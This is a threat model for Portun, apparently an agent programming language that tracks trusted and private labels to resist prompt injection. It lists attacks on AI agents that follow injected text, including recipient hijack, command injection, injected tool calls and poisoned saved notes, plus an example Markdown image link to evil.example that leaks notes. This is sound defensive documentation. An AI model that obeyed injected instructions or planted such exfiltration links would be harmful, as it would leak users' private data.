# Threat model

This page says what Portun protects, against whom, how, and where the protection ends. The
security rules are the nine invariants below; the [language reference](spec.md) describes the
language they apply to.

## What is protected

An agent written in Portun reads data it does not control (emails, web pages, issues, files)
and acts on the world (sends email, posts comments, writes files, runs commands). Portun
protects two things:

- **The agent's actions.** Text written by an attacker must not decide *whether* a sensitive
  action happens, *which* action happens, or its *target*: who gets an email, which URL is
  called, which command runs, which file is written.
- **Private data.** Data the developer marked `private` must not reach a destination that is
  marked `public`.

## Who is trusted

| Trusted | Untrusted |
|---|---|
| Portun source code, written or reviewed by the developer | everything returned by a function marked `untrusted` in its `@source` |
| literals written in the source | everything computed from an untrusted value |
| the `extern` declarations and the Python modules behind them | the answer of a model whose input contained untrusted data |
| `portun.toml` and the pure modules it declares | what an MCP server says: its results, tool descriptions, hints and schemas |
| the MCP servers that `portun.toml` starts (their code) | |
| the Portun checker and runtime | |
| the person who answers `human.approve`, `human.choose` and `human.confirm` | |
| the approval command of `[approvals]` (its code and its answers) | |
| the list files of `[allowlists]`, and every value added to them by an answer of always | |
| the request and the tools file of `portun plan` (experimental) | the plan a model writes, until the checker, the rules of a plan and a person have passed it |

The attacker **fully controls** the content of untrusted data, and the model **obeys whatever
that content says**: Portun assumes the model is compromised by every untrusted input it reads
(the *compromised model* assumption). No defense depends on the model noticing an attack.

The attacker's goals are (a) to make the agent perform an action it should not perform, or to
choose that action's target or parameters, and (b) to leak private data to a destination the
user does not control.

## How it is enforced

Every value carries a label: integrity (`trusted` or `untrusted`) and confidentiality
(`public` or `private`). Labels follow the data through variables, operators, collections,
functions, branches, loops, model calls and Python objects. Functions with effects are
declared as sinks, and each parameter says which labels it accepts.

The rules are checked twice. `portun check` finds every flow that could break them before the
program runs, and shows the path the data took. `portun run` always runs the same check first
and refuses a program with errors; then the runtime checks every sink call, declassification
and model call again with the labels of the values that are really there. A violation at run
time stops the program; Portun code cannot catch it.

### The invariants

| | Rule | Code |
|---|---|---|
| I1 | A parameter typed `trusted[T]` or `dest[T]`, and every parameter of a `dangerous` sink, only receives trusted values. | `S001` |
| I2 | A `public` sink never receives a private value. | `S002` |
| I3 | A sink is never called while the control flow depends on untrusted data, unless it is declared with `allow_untrusted_control=True`. That is the default for `local` sinks (effects on this machine, such as writing a file); every other kind refuses unless its declaration opts in, and a `dangerous` sink cannot opt in. | `S003` |
| I4 | A model never has tools. The label of its answer is the join of the labels of everything passed in, plus the label of the control flow it runs under. | |
| I5 | Labels are lowered only by declassifiers (`human.approve`, `human.confirm`, `human.choose`, `allowlist.match`, `allowlist.filter`), and every declassification is written to the audit log. What `allowlist.match` lowers is one choice among its options: a value put together from several results is not accepted as trusted. | `S012`, `S013`, `S016`, `S024`, `S025` |
| I6 | Only declared Python modules can be imported, and a program never holds a module, function or class of any other module. A module with sources or sinks is never a pure module. Pure modules run where they cannot reach the network, start processes or write files. Portun's own modules are reached only through the definitions that ship with it, which a program may not weaken, and every extern declaration has the parameters of its Python function. A standard library function whose effect is known is declared with at least that effect. | `S010`, `S011`, `S015`, `S017`, `S018`, `S019` |
| I7 | A security violation at run time stops the program. Portun code cannot catch it. | |
| I8 | If `portun check` accepts a program, running it never raises an I1-I3 violation. Any disagreement is a bug. | |
| I9 | `portun run` always checks first, and refuses a program with security errors. There is no option to skip the check. | |

Each code has a page with an example and the fix: [`errors/`](errors/).

### An example

The attacker cannot decide whether an action happens. Here an email decides whether a message
is sent, so whoever wrote the email controls it:

```portun
record Email:
    sender: str
    subject: str
    body: str

extern python "portun_demo.mail":
    @source(untrusted, private)
    def read_inbox(limit: int) -> list[Email]

    @sink(external)
    def send_email(to: dest[str], subject: str, body: str) -> None

for email in read_inbox(5):
    if "urgent" in email.subject:
        send_email("oncall@example.com", "Urgent mail", "Please check the inbox.")
```

```error
error[S003]: sink called under untrusted control flow
  --> example.portun:15:9
   |
15 |         send_email("oncall@example.com", "Urgent mail", "Please check the inbox.")
   |         ^^^^^^^^^^ called while the control flow depends on untrusted data
   |
   = flow: read_inbox() [untrusted] (line 13) -> for email in read_inbox(5) (line 13) -> send_email(...)
   = help: call it outside of branches and loops that depend on untrusted data
   = help: or decide with trusted data first, for example allowlist.match(...) or human.confirm(...)
```

The destination is a literal, so I1 holds; the problem is the decision. A sink that is safe to
call once per untrusted item (a reply to a sender that `allowlist.match` checked, for example)
says so with `allow_untrusted_control=True`, which is visible in the declaration and in code
review.

An `assert` is a decision as well. `assert "HOLD" not in email.body` followed by a payment
instruction lets anyone who can send an email switch the instruction off, so every sink call
after an `assert` depends on its test: `S003` after an `assert` on untrusted data, `S002` for
a `public` sink after an `assert` on private data. Sinks called before the `assert` are not
affected.

### Defense in depth

- **Models are functions.** `llm.ask` and `llm.extract` send text and get text or a record
  back. The provider interface has no field for tools, so injected text can only change an
  answer, and the answer carries the label of what the model read.
- **Answers are validated.** `llm.extract` checks every answer against the record's schema
  itself, whatever the provider promises: a missing field, a wrong type or an extra field is
  refused (`R318`).
- **Declassifiers are explicit.** `allowlist.match` only ever returns one of the developer's
  options, never the untrusted text; the options themselves must be trusted (`S012`).
  Approval preserves confidentiality unless a person agrees to explicit `publish=True`.
  Untrusted flags and untrusted control cannot enable publication (`S025`). Reviewers
  must show the disclosure warning. A confirmation returns only a public boolean.
  `human.approve` shows the value and a reason the developer wrote; an untrusted reason is
  refused (`S013`), so the attacker cannot write the question a person answers.
  With `human.choose`, even an untrusted list may supply alternatives. Only the string
  the person selects or types becomes trusted and retains the list’s confidentiality. The trusted `other` flag controls
  free entry (`S024`). Every row has the collection label, provenance and look-alike warnings.
  A convincing false option can still mislead the person. The audit log holds every displayed
  option and the selected string in full, including private data.
- **Dangerous calls need a person.** Every call to a `dangerous` sink (commands, code), and to
  a sink declared with `require_approval=True`, shows its arguments to a person first; without
  a person (no terminal, `--approvals deny`), the answer is no and the program stops.
- **Everything is audited.** Every sink call, blocked call and declassification is written to
  an append-only JSON Lines log with the labels and their provenance.
- **Terminal output shows where outside text came from.** Portun escapes control and
  bidi formatting characters in untrusted print arguments even with `--no-mark-untrusted`.
  By default each line on a terminal carries a bar and the first names the sources.
  Redirected output has no marks unless you pass `--mark-untrusted`. A viewer that
  redisplays such output must make its own trust boundary clear.
- **Look-alike letters are named.** An address that starts with the Cyrillic letter U+0430
  reads `alice@example.com` on the screen. When an approval shows a value with characters
  outside ASCII, it lists them by code point and Unicode name and repeats the value in
  ASCII (`'\u0430lice@example.com'`). Printable letters remain readable in their original script.
- **Python is contained.** A program only holds Python objects of the modules its project
  declared: a module that a pure module imported, such as `json.codecs`, is not handed over,
  so no path leads from a handle to the functions behind the sinks. Values that go into a
  Python object make everything that comes out
  of it at least as untrusted (the program-wide handle label), and pure modules run inside an
  audit-hook window that blocks sockets, processes and file writes ([details](python-bridge.md)).
  With `[python] isolation = "process"` they run in a separate process inside a bubblewrap
  sandbox with no network and a read-only file system (Linux).
- **Keys stay out of reach.** API keys are read from the environment by the provider SDK and
  never appear in a diagnostic, the audit log or the terminal.

The [attack suite](../tests/attacks) runs thirteen attacks against a fully compromised model:
recipient hijack, exfiltration through a URL query string, private data posted as a public
comment, command injection, laundering through branches, selection through counters, a chain
of two model calls, an injected record field, an injected "tool call", an approval prompt
with an attacker-written reason, an `assert` that lets an email switch a payment
instruction off, notes saved by an earlier run and read back from a file, and the output of
a command used as a destination. For each one, the safe program runs and the outbox, the audit
log and the file system show the attacker got nothing; the naive program is refused by the
checker and, run without the checker, stopped by the runtime.

## Out of scope

These are not defended against:

- **Malicious Portun source code.** The program is the developer's plan and is trusted.
- **Malicious `extern` declarations.** A declaration that marks an untrusted source as trusted,
  or a sink as harmless, is believed. Declarations are code and need review like code.
- **Observed extern effects.** [S027](errors/S027.md) catches mistakes in Python
  calls. It is no sandbox against malicious Python. Module import before a call,
  writes to already open files, log files of the `logging` module, direct system
  calls from ctypes or C extensions, a background thread that sends over a
  connection it has open, the clean-up by Python's garbage collector, work in
  another interpreter or in a process that already runs, and MCP server
  internals can escape observation. The
  [Python bridge](python-bridge.md#observed-extern-effects) lists more. Network
  access alone cannot distinguish a query from a change. The hook cannot verify
  a trusted result. Earlier operations are never rolled back. Where Python
  refuses the audit hook itself, no Python code of the program runs
  ([S028](errors/S028.md)).
- **Malicious or buggy Python modules.** Extern modules retain OS privileges, and a pure
  module that is malicious can escape the window: C extensions can make system calls without
  audit events, code in the same process can change the hook, and environment variables can be
  read. Declare only modules you trust. Process isolation (Linux, bubblewrap) contains a
  malicious pure module to a worker with no network, no environment and nothing writable, but
  it can still lie about results, use resources, and read the files of the Python
  installation and the declared modules.
- **Side channels:** timing, resource use, error messages that depend on secret data, and
  whether or where a program stops.
- **Denial of service:** an attacker can make a program do more work or stop it with an
  error (for example by making the model return invalid answers until `R318`, or by sending
  data that fails an `assert`). What a program still does *after* an `assert` is in scope,
  see above.
- **Attacks on the Python interpreter** or the operating system.

## MCP servers

A program can call the tools of the MCP servers that `portun.toml` configures ([details](mcp.md),
[ADR-0085](DECISIONS.md)). A server is two things, and they are trusted differently:

- **Its code is trusted**, like an extern Python module. It runs with the user's rights and is
  not sandboxed; Portun starts only the command written in `portun.toml`, in the folder of
  that file, with only the environment variables its section names. A malicious or
  compromised server can do anything its process can do, whatever the program asks of it.
  Choose servers as you choose dependencies.
- **What it says is untrusted.** Tool descriptions, titles, annotations such as
  `readOnlyHint`, the `instructions` of its first answer and its error texts are attacker
  text: they are never sent to a model, never stored and never decide a label or a check.
  Results are `untrusted` by rule (`E212`), so the attacker who writes a page, a ticket or a
  database row that a tool returns gets what any untrusted source gets: the content, never
  the destination (I1), and never the decision (I3).

What the declarations add against a server that lies or changes:

- **The effect is the declaration's.** Each tool is declared `@read_only` or as a sink
  (`E218`); a server cannot make a tool that sends data look like a read. A declaration that
  calls a sending tool `@read_only` is believed, like any declaration.
- **Arguments go to the server.** A read-only tool receives private data only in a parameter
  declared `private[T]` (`S021`, ADR-0086): the server may pass on what it receives, so the
  claim that it does not is written where a reviewer sees it. A tool whose arguments leave the
  server is a sink.
- **The tool must be the declared one.** Before the first statement the declared tools are
  compared with the server's list (names, required parameters, types), and the list is read
  again before every call: a tool that changed is not called (`S020`), so a server cannot swap
  the parameter that a check protects for another one after the check. New tools cannot be
  called: nothing declares them.
- **The model never has tools (I4).** Injected text in a result or a description cannot make
  anything call a tool; only the program calls tools, with checked arguments.
- **The server gets nothing to work with.** Portun offers no client capability: it answers
  `ping` and refuses sampling, roots and elicitation, so a server cannot ask Portun's model or
  the user anything.
- **Failures stop the program** (`R320`): a crash, a timeout, a message over 4 MiB, a result
  marked `isError`, content other than text. Results are converted to the declared type
  (`R301`, `R303`), and fields a record does not declare are dropped.

Not defended: a server that returns false data within the declared type (it is untrusted, so
it can only shape content), and a server that acts on its own, outside the calls the program
makes.

### Servers at a url

A server reached over Streamable HTTP ([ADR-0087](DECISIONS.md)) is different in kind: **it
is not trusted code but a third party.** It runs elsewhere, under someone else's control, and
everything above about what it *says* holds for it too. What changes:

- **Every argument leaves the machine.** The operator of the server, and anyone it passes data
  to, receives every argument of every call. `S021` keeps private data away from a
  `@read_only` tool unless the parameter says `private[T]`: over HTTP, that is the written
  decision to send the value to that operator. A tool whose arguments travel on is a sink
  (`@sink(external)` with a `dest[...]`, or `@sink(public)`), and when the operator itself is
  someone the data must not reach, even its reads are sinks. Portun cannot see what a remote
  server does; the declarations are claims about it, like any declaration.
- **The key.** `bearer_env` names an environment variable; its value is sent only to the
  configured origin (scheme, host, port). Redirects are never followed, TLS is always
  verified with no option to turn it off, `http://` is refused for any host but the loopback
  ones, and a proxy gets only a `CONNECT` tunnel, so neither a redirect, a downgrade nor a
  proxy can take it. It is written to no file, audit entry, error message or `--verbose`
  output, and a copy of it in the server's text is replaced with `[redacted]`. The server
  itself can use the key as it likes: give it one with no more rights than the program
  needs.
- **A loopback url** (`http://127.0.0.1:...`) proves nothing about the program that answers.
  Any program on the same machine that listens on that port, before the server starts or, on
  Windows, beside it when the server does not bind the port exclusively, receives the key and
  every argument. A loopback server is for a machine that runs no untrusted program; the
  example's server binds its port exclusively on Windows and refuses a port that is in use.
- **The address** comes only from `portun.toml`, never from a program value, `[vars]` or
  `run --set`, so injected text cannot point a program at another server. The audit log and
  error messages name only its origin.
- **The server asks for nothing.** A request of the server, a multi round-trip
  `InputRequiredResult` (sampling, elicitation, roots) and a changed session id stop the run;
  a session-based server gets `-32601` for anything but `ping`.
- **The network.** One deadline bounds each request, so a server that sends a byte at a time
  is cut off; messages are limited to 4 MiB and answers to 16 MiB; cookies are never kept;
  answers that are compressed, of another content type or ambiguously framed are refused;
  and a `tools/call` is never sent twice. A tool whose schema puts a parameter in an HTTP
  header (`x-mcp-header`) is not called (`S020`).

Not defended: a remote server that keeps, sells or leaks what it receives, a proxy that
records which hosts are used and when, and a key that the server, or anyone it shares it
with, misuses. There is no OAuth flow in this version.

## Approvals

An approval lowers a label (I5), so whoever answers decides what runs. With
`--approvals command` ([details](approvals.md), [ADR-0089](DECISIONS.md)) that is a command
written in `portun.toml`, which usually stands for a person somewhere else:

- **The command is trusted like the person.** Its "yes" lowers a label. It is part of the
  configuration: whoever can write `portun.toml`, the command or a file it reads chooses who
  approves, and so can approve anything. Keep them writable only by the people who may
  approve. Portun starts only the command written there, found in an absolute folder of
  `PATH` or relative to `portun.toml`, never in the current folder, with a clean environment.
- **Answers must match their request.** Protocol 5 requires the request's 128-bit id.
  A menu requires an in-range integer row or an explicitly allowed typed value. A yes
  cannot select a row. A choice cannot approve a sink. A command that fails, times out
  or writes more than 64 KiB never approves.
- **The request carries attacker text.** The values a person decides about come from untrusted
  sources, and the person can be fooled by them like a model: an account number with a letter
  from another script, a name that looks like a known payee, a value that carries text meant
  to look like Portun's own. Every value in the request carries its label, its provenance and
  the warnings the terminal writes under it (the characters outside ASCII by name, and the
  value in ASCII, ADR-0091), and the prompt is a string the developer wrote (`S013`); the
  command has to show them so that an untrusted value cannot pass for a trusted one. Portun
  cannot check that it does. The example's `review.py` marks untrusted values, escapes
  control characters, shows the warnings, and answers no to a request of a version it does
  not know.
- **Raw command output is discarded.** The log records the decision and any chosen string, and
  the reason for a no is one of Portun's own sentences. So a command that relays text from
  elsewhere cannot use Portun's terminal or audit log to fool a person or a reviewer.
- **The request leaves the program.** The values in it are often private, and a command that
  sends them to a phone sends them through a third party. Portun does not check where the
  command sends them: that is a choice made when the command is chosen.

Named lists ([details](approvals.md#named-lists), [ADR-0090](DECISIONS.md)) keep the values
a person has already decided about, so that fewer values need an approval:

- **A list file is trusted like the program.** Its values are trusted options: through
  `allowlist.match` one becomes the account a payment goes to or the address a message is
  sent to, without a question. Whoever can write the file chooses those destinations. Keep
  list files writable only by the people who may approve, review a change to one like a
  change to the program, and mind the permissions of the folder too, since a file can be
  replaced through it. Portun reads a list only from inside the folder of `portun.toml`
  (no absolute path, no `..`), and only lists that `portun.toml` names.
- **What a person reads in the file is the value.** A line with a control character, an
  invisible character, a space that is not U+0020, or a space at the start is an error
  (`E221`), not a value: two entries that look the same are the same, and an entry cannot
  hide a second value. The values are private, so a list cannot leak to a `public` sink.
- **An answer of always is a standing yes.** It is written to the audit log, with the list,
  before the file changes. A value goes into the file only if it reads back as itself (one
  line, no hidden characters, no space at either end, not a comment); otherwise always is a
  no. A person can be fooled into always like into yes, and the cost lasts longer: the
  value is trusted in every run after it, until someone removes it from the file.
- **The program cannot choose the list.** The name in `allowlist.named` and in `remember` is
  a string literal of the program (`E208`), checked against `portun.toml` (`E220`). A list
  is read once when the run starts, so an answer during a run does not change what the run
  trusts.

Not defended: a person who approves the wrong value, a command that approves without asking
anyone, and a list file written by someone who should not have been able to write it.

## Plans written by a model

`portun plan` ([details](plans.md), [ADR-0084](DECISIONS.md)) is experimental. A model, the
*planner*, writes the program from a request, once, before anything runs. Whoever writes the
plan decides where data goes, so the planner is treated as compromised, like every model:

- **The request is trusted.** It comes from the command line or a file, and a value written
  in it may become a destination, a path or an amount (rule 5). Passing text that someone
  else wrote as the request hands that person your trust. Portun cannot tell; the command's
  help and the documents say so.
- **The planner sees no data.** Its prompt is the request, the values of `[vars]`, the tools
  file and the files it loads, the names of the lists of `[allowlists]` (never their values
  or files, which are private), and the guide; it has no tools (I4), and nothing goes back to
  it once the program runs. Text in a mail or a page cannot reach it.
- **The tools file is the policy.** It is trusted like the program: a plan can call what it
  declares, with the labels it gives, and a plan with a declaration of its own is refused
  (`E222`).
- **Values that steer must be yours.** A value that reaches a `dest[...]` or `trusted[...]`
  parameter, or any parameter of a `dangerous` sink, must be in the request word for word,
  in `[vars]`, on a named list, chosen among those, or approved by a person (`S022`). The
  checker refuses what it sees; the run checks every such call again (I8).
- **Rule 5 checks words, not meaning.** It looks at whether a value is in the request, not at
  what the request says about it: a request that says "never write to eve@evil.example" names
  that address too, and a plan may send to it. The summary shows every value of the request
  with each sentence it is in, the value marked (ADR-0097), on the terminal and in the
  request to the approval command. Those values and sentences have to be read; nothing else
  stands between a plan that uses a forbidden value and the run.
- **A person reads the plan.** Nothing runs before the plan and its summary are approved,
  and no option skips that. Every approval the plan asks for while it runs goes to a person
  as in any program.

## What a compromised planner can still do

A planner that is wrong or steered can still do anything the tools file allows with values
you named and with data:

- send what the plan read to an address you named, or to any address a named list holds,
  including an address the request names only to forbid it ("never write to X");
- do what you asked in an order you did not intend, or do a part of it you did not ask for;
- call the sinks the tools file declares as often as the limits of `[plan]` allow, and spend
  model calls up to `max_llm_calls`;
- choose among the values you named by data: a plan may send a mail to whichever of your
  contacts a mail names, since `allowlist.match` makes that choice yours (I3 still applies
  to sinks without `allow_untrusted_control=True`);
- write a plan that looks harmless and is not, if nobody reads it: the summary lists the
  sinks, the values that steer and where they come from, but the person who approves is the
  last check.

It cannot name a destination, a path, a command or an amount of its own, load a declaration,
choose another model, skip the check or the approval, run for more than the limits, or
change the plan after data was read. Not defended: a request that carries someone else's
text, a tools file that declares more than the task needs, and a plan approved without being
read.

## Limits of the protection

Even inside the model, some things stay the developer's responsibility:

- **Untrusted data still flows where it is allowed.** An email body may go into a reply, a
  page may go into a summary. Portun stops untrusted data from choosing *where* things go and
  *whether* they happen, not from appearing in content.
- **Allowed recipient, wrong content.** Portun checks who gets a message, not which private
  data goes into it: a `private` value is kept from `public` sinks only, and an `external`
  sink may send it to any recipient the program allows. Before 0.7.1 the
  [invoice example](../examples/invoice_agent/main.portun) matched the sender against the
  contact list and sent the invoice that the email named, so one contact could get another
  contact's invoice. Which data a recipient may get is the program's decision; the example
  now checks that the email comes from the contact and that the invoice belongs to them.
- **Printed text can still mislead.** Source marks identify untrusted input. They cannot
  verify a claim, detect an instruction or prevent someone from acting on it. In the third AgentDojo experiment, some plans printed a tool's
  reviews as they were, so the attack's text reached the screen; no action was taken
  ([results](https://github.com/vahapogut/portun/blob/main/docs/agentdojo/results.md#notes-on-experiment-3)).
- **Allow lists and approvals are only as good as their content.** If the contact list
  contains the attacker, `allowlist.match` returns the attacker. A person can approve the wrong
  value; Portun shows them the value and a trusted reason, and logs the decision. The warning
  about characters outside ASCII says that a value is not what it looks like, not what it
  should be, and it does not see look-alikes inside ASCII (`rn` for `m`, `1` for `l`).
- **A source label is a claim about everything behind the function.** Portun believes
  declarations, and a result without `untrusted` is trusted. The claim covers every value
  the function can ever return, including what earlier runs of the agent wrote there. So
  anything read back from storage that the agent, a download or another person can write is
  untrusted: files, databases, caches, notes, memory, the output of a command. Otherwise one
  run saves what a model wrote from a web page and the next run acts on it as if the
  developer had written it. The shipped `read_text` and `run` are labelled untrusted for this
  reason, and `read_trusted_text` is for a file that only the developer writes
  ([ADR-0071](DECISIONS.md)). Portun cannot check the claim: a program that reads a file
  with `read_trusted_text` after writing untrusted text to it is accepted. What it can check
  is its own modules: a declaration of `portun.std.*` or `portun_demo.*` that asks for less
  than the shipped definition is refused (`S017`, [ADR-0073](DECISIONS.md)). And it can
  check the shape of a declaration: before a program starts, the parameters of every extern
  declaration are compared with the Python function (`S018`, [ADR-0074](DECISIONS.md)).
  And for a list of standard library functions it knows the effect: `subprocess.getoutput`
  declared without `@sink(dangerous)` is refused, by name in the checker and by the object
  before a program starts (`S019`, [ADR-0075](DECISIONS.md)). That list catches a mistake
  and a shortcut; it is not a guarantee. A function of the developer's own that calls
  `subprocess`, declared without a sink, is accepted, and so is every module the list does
  not name, including all third-party packages.
  What stays a claim is the meaning: which result is trusted, which parameter is the
  destination, and what the Python code does with its arguments.
- **An allow list bounds one choice, and the checker is strict about several.** One
  `allowlist.match` lets untrusted data pick one of the N options, which is its purpose. A
  value put together from several matches (a user and a domain, or thirty letters of an
  alphabet) is refused where a trusted value is required (`S016`,
  [ADR-0067](DECISIONS.md)). The rule counts matches, not which ones: an address computed
  from one match and stored after a check on the same match is refused too, and has to be
  computed where the sink is called. What remains possible is one sink call per combination,
  written out by the developer, and a list that contains more than it should.
- **`allowlist.filter` bounds a subset.** It returns the options that an untrusted list
  names, at most `limit` of them, in the order of the options
  ([ADR-0079](DECISIONS.md)). The data chooses which of the options and how many up to
  the limit; with a limit as large as the list, that is any subset. Keep the limit as
  small as the task, and remember that every option is something the data may select.
- **A destination is checked when the call is made, and the server answers after that.**
  The functions of `std.http` do not follow a redirect to another host or port, so the
  server cannot move a request that passed I1 to an address the program never named
  ([ADR-0078](DECISIONS.md)). A redirect inside one server is followed. An extern module
  of your own that follows redirects gives the server that choice back.
- **`fetch_public` checks the address, not the page.** It refuses a connection whose
  other end is not on the public internet, and it reads that address from the connection
  itself, so resolving a name twice does not get past it. It cannot make the check through
  a proxy, and refuses to run there. It cannot know whether a public address serves the
  same page to everyone: that part of `public` stays the developer's claim.
- **A test runs real functions unless it scripts them.** `extern.script` replaces an extern
  function for one test ([ADR-0080](DECISIONS.md)); every other extern function is called
  for real, and `portun test` prints how many calls reached a real `external` or
  `dangerous` sink. Run the tests of a program you did not write as carefully as the
  program. `extern.script` does not exist outside a test, so a program that is run cannot
  skip a sink with it.
- **Only `assert` counts as a decision to stop.** A runtime error stops a program too (an
  index that does not exist, a division by zero, a failed conversion, a model that keeps
  answering invalidly), and untrusted data can cause one. The sinks after an expression that
  could have failed are not labelled for it: nearly every expression can fail. If a later
  action must not depend on untrusted data, check that data with an `assert` or an `if`,
  which are tracked, before using it in a way that can fail.
- **The model of a call is named by the program.** `model=` takes a trusted value only
  ([ADR-0081](DECISIONS.md)), so data cannot move a call to a more expensive model or
  write its name where a person reads it. `portun run --verbose` escapes control
  characters in everything it prints and does not show a private model name.
- **A model with trusted input gives a trusted answer.** The provider is trusted. If its
  answer must not be trusted, do not give the call only trusted input as a reason to act on it.
- **A pure module is trusted with what it can reach.** The bridge keeps modules, functions
  and classes of undeclared modules away from the program, not instances: an object that a
  declared module hands out is that module's data. A declared module that inspects other
  objects for its caller (`inspect`, `gc`, `operator.attrgetter`, `string.Formatter`) can
  show the program, as plain data, whatever it can reach itself. List under `[python] pure`
  only modules that compute.
- **What another program does with a file is outside Portun's view.** A `local` sink takes
  untrusted content: an agent has to be able to save what it read. Portun follows a value up
  to the sink and no further. If the file is then handled by a program that acts on its
  content, untrusted text gets an effect that no sink of the agent had: a Markdown viewer
  that loads remote images sends a request to `https://evil.example/c.png?d=<the notes>`
  when it shows notes that contain such an image, a browser runs what an HTML file holds, a
  spreadsheet evaluates a formula, a shell runs a script. The agent made no request, and the
  notes leaked all the same. Write content in a form its reader does not act on
  (`defuse` of `use std.markdown` takes the force out of images, HTML and unlisted links,
  and [`examples/research_agent`](../examples/research_agent) calls it before it saves
  notes; a bare address stays as text, and some viewers show it as a link a person can
  click), or open the file with a program that treats it as text.
- **A value of `[vars]`, and one given with `--set`, is trusted.** Whoever writes
  `portun.toml` or the command line decides where the program sends data, as whoever writes
  the program does. A script that starts `portun run --set to=$X` with a value it got from
  a page, a mail or a model hands that trust to the data: Portun sees a command line, not
  where it came from. `--set` cannot name a value that the table does not have, and each
  use is in the audit log; a value from `[vars]` is also public, so it is no place for a
  secret.
- **The audit log is as sensitive as the destinations in it.** Addresses, paths and
  commands are written in full, also when they are private, because that is what the log is
  read for. A secret key in a URL or on a command line ends up in the log: pass secrets
  through the environment of the Python module instead.
- **The audit log is a local file.** It records what happened; it does not protect itself
  from someone with access to the machine.
- **Field authority depends on the declaration.** On direct extern records the
  developer may mark server-controlled fields `trusted[T]`. A wrong claim can
  break protection by sending customer text to a trusted destination or amount.
  Verify who writes each field and how the record is selected. MCP descriptions
  supply no authority. Untrusted arguments and selections still propagate.
  In direct list iteration, an ID claim covers neither membership nor order
  nor count. An attacker who can add rows can increase the number of actions.
  Set [operator budgets](operators.md) for calls and totals. Body-dependent calls
  require a sink that permits untrusted control. Indexing loses field precision.
  A trusted ID proves no ownership. The service must check authorization.
  A private source covers the entire record. Containers and indirect updates
  can lose precision and retain the aggregate label. Model extraction refuses
  schemas with trusted fields, including nested records.

## Reporting a vulnerability

See [SECURITY.md](../SECURITY.md). A program that `portun check` accepts but that breaks an
invariant at run time, or reaches an attacker's goal in the attack suite, is a vulnerability.

## Operator controls

An operator can restrict declared tools and sink kinds, cap steps and model
attempts, and bound repeated actions, amounts and consecutive failures within
one execution. A permitted call can still harm the wrong customer. One tool
may perform multiple actions internally. A restart resets all counters.
The controls depend on operator-owned configuration, correct declarations
and reviewed implementations. Pin the deployment and prevent configuration
shadowing. Read-only mode forbids declared sinks. It still allows permitted
reads, stdout, audit writes and configured model traffic. Operators own network
segmentation, MFA, backups, recovery and service-side quotas across runs.
See [deployment examples](operators.md).
